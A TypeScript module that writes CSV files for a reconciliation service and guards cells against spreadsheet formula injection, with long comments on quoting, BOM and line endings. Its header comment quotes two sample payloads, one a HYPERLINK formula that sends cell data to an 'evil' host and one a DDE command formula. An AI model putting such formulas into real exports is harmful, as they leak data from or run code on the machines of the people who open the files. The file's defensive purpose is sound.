/**
 * Writing CSV that a spreadsheet cannot corrupt and cannot be tricked by.
 *
 * ═══════════════════════════════════════════════════════════════════════════
 *  WHY THIS IS SIXTY LINES OF OUR OWN AND NOT A DEPENDENCY
 * ═══════════════════════════════════════════════════════════════════════════
 *
 * Joining values with commas is three lines, and every one of the problems
 * below is a thing those three lines get wrong. A library would get the
 * quoting right and, by default, still write a description beginning with `=`
 * straight into the cell, because formula neutralisation is an application
 * policy and not a serialisation rule: a CSV file containing `=cmd|...` is
 * valid CSV. So the part a library would do for us is the part that is
 * trivial, and the part that matters would still be written here.
 *
 * What is NOT trivial is deciding what to do, and that is what the comments in
 * this file are: the policy, stated once, for every export this service grows.
 *
 * ═══════════════════════════════════════════════════════════════════════════
 *  THE FOUR FAILURES THIS FILE EXISTS FOR
 * ═══════════════════════════════════════════════════════════════════════════
 *
 * 1. FORMULA INJECTION, which is a vulnerability and not a formatting nit.
 *    Excel, LibreOffice and Google Sheets all treat a cell whose first
 *    character is `=`, `+`, `-` or `@` as a formula. A `description` is free
 *    text from whoever created the transaction, so `=HYPERLINK("http://evil/
 *    ?d="&A1,"Click")` or `=cmd|'/c calc'!A1` in that field is code that runs
 *    on a reviewer's workstation when they open the reconciliation file. The
 *    attacker needs nothing but the ability to create a transaction, and the
 *    victim is the person whose job is to open this file. See csvText for what
 *    is done about it and why that choice over the alternatives.
 *
 * 2. STRUCTURAL CORRUPTION. A comma, a double quote or a newline inside a
 *    value shifts every following column, or ends the row early. A description
 *    is free text, so all three arrive in practice. RFC 4180 quoting fixes it
 *    and `csvText` applies it; `parseCsv` in the tests proves the round trip
 *    rather than asserting on the escaped bytes.
 *
 * 3. ENCODING. Excel on Windows reads a CSV with no byte-order mark in the
 *    system code page, not UTF-8, so "Yaoundé" opens as "YaoundÃ©". In a
 *    francophone market that is most of the names in the file. The
 *    `Content-Type: text/csv; charset=utf-8` header does not help: by the time
 *    Excel sees the file it is bytes on disk and the header is long gone. So
 *    the BOM goes in the file. See UTF8_BOM.
 *
 * 4. LINE ENDINGS. RFC 4180 says CRLF, and CRLF is what every spreadsheet on
 *    Windows expects. See CSV_ROW_TERMINATOR.
 */

/**
 * The UTF-8 byte-order mark, EF BB BF once encoded.
 *
 * ── WHY EMIT IT, GIVEN THAT IT IS NOT REALLY NEEDED FOR UTF-8 ─────────────
 * A BOM carries no information in UTF-8: there is no byte order to mark. It is
 * emitted because it is the only in-band signal Excel honours, and the cost of
 * omitting it is every accented character in the file being wrong for the
 * single most likely reader. "Yaoundé", "Débourse", "Ngaoundéré" are ordinary
 * values here, not edge cases.
 *
 * The cost, stated honestly: a naive parser that reads the first line and
 * compares it to "id" sees "\uFEFFid" and does not match. Every mainstream CSV
 * reader strips it (Python's `utf-8-sig`, pandas, Excel, LibreOffice, Google
 * Sheets, csvkit, DuckDB), and the header row of this export is for humans
 * anyway: a machine reading it back wants `amount_minor`, which is not the
 * first column. Readable-by-Excel wins over tidy-for-cut(1).
 */
export const UTF8_BOM = '﻿';

/**
 * CRLF, because RFC 4180 section 2.1 says so and because a bare LF makes older
 * Excel on Windows read the whole file as one row. A Unix reader is happy with
 * CRLF; the reverse is not true, so there is no trade here.
 */
export const CSV_ROW_TERMINATOR = '\r\n';

/**
 * The characters that make a spreadsheet treat a cell as something other than
 * text, as a leading character.
 *
 * `=` and `@` start a formula outright. `+` and `-` start one too, which is why
 * `-5 overdue` becomes a formula error rather than a label. Tab and carriage
 * return are in the list because a leading one is stripped by the spreadsheet
 * before the cell is classified, so `\t=1+1` is a formula with an extra step.
 */
const FORMULA_LEAD_CHARACTERS = new Set(['=', '+', '-', '@', '\t', '\r']);

/**
 * The prefix that turns a formula back into a label.
 *
 * ── WHY AN APOSTROPHE, AND WHAT THE ALTERNATIVES COST ─────────────────────
 * Four options exist and none is free, because neutralising means changing the
 * value:
 *
 *   Strip the leading character. Loses data, and does it silently: "-500 fee"
 *   becomes "500 fee", which is a different fact about money.
 *
 *   Prefix a tab or a space. Works, and is INVISIBLE in the cell, so nobody
 *   can tell that the file does not say what the database says. An invisible
 *   edit to a reconciliation record is the worst of these options.
 *
 *   Wrap the value as `="..."`. This is the trick usually recommended for
 *   forcing Excel to treat something as text, and it is excluded here on
 *   principle: the whole point of this function is that a cell in this file is
 *   never a formula. Writing one deliberately to defend against formulas
 *   leaves the reader no rule they can rely on.
 *
 *   Prefix an apostrophe, which is what this does. The apostrophe is the
 *   spreadsheet's own text marker, so Excel and LibreOffice show the original
 *   string and nothing evaluates. In a plain-text reader the apostrophe is
 *   visible, which is the point: the file shows that it was altered, and the
 *   alteration is one deterministic character a machine can strip. A visible
 *   change beats an invisible one on a record someone reconciles against a
 *   bank statement.
 *
 * Applied ONLY when the value already begins with a dangerous character, so an
 * ordinary description is byte-identical to what the database holds.
 */
const TEXT_MARKER = "'";

/** The characters that force RFC 4180 quoting, per section 2.6. */
const MUST_QUOTE = /[",\r\n]/;

/**
 * A free-text field: neutralised against formulas, then quoted per RFC 4180.
 *
 * Use this for every value that came out of the database as text, including
 * ones that "cannot" start with a dangerous character. `status` is an enum and
 * `currency` is an allow-listed three-letter code, so neither can, and running
 * them through here anyway costs nothing and removes the need for a reader to
 * verify that claim.
 *
 * Null becomes an empty field rather than the text "null", which would be
 * indistinguishable from a description that literally says "null".
 */
export function csvText(value: string | null): string {
  if (value === null || value.length === 0) {
    return '';
  }

  const guarded = FORMULA_LEAD_CHARACTERS.has(value[0])
    ? `${TEXT_MARKER}${value}`
    : value;

  return quote(guarded);
}

/**
 * A numeric or date field this code generated: quoted if it somehow needs it,
 * never formula-guarded.
 *
 * ── WHY THESE DO NOT GET THE APOSTROPHE ───────────────────────────────────
 * A negative amount starts with `-`, and prefixing it would turn a number into
 * text: the column would stop being summable and a reviewer's SUM() would
 * return 0 with no error. The leading `-` only matters when the value could
 * have been chosen by an attacker, and these values are produced here from a
 * `bigint` and a `Date`. The quoting check is kept because it is cheap and
 * because a row whose columns shift is a worse failure than a redundant pair
 * of quotes.
 */
export function csvNumeric(value: string): string {
  return quote(value);
}

/** One row, terminated. Fields are already escaped by the callers above. */
export function csvRow(fields: readonly string[]): string {
  return `${fields.join(',')}${CSV_ROW_TERMINATOR}`;
}

function quote(value: string): string {
  if (!MUST_QUOTE.test(value)) {
    return value;
  }

  /* A double quote inside a quoted field is escaped by doubling it, not by a
     backslash: RFC 4180 section 2.7. Backslash escaping is the mistake that
     makes a value containing a quote shift the rest of the row. */
  return `"${value.replaceAll('"', '""')}"`;
}
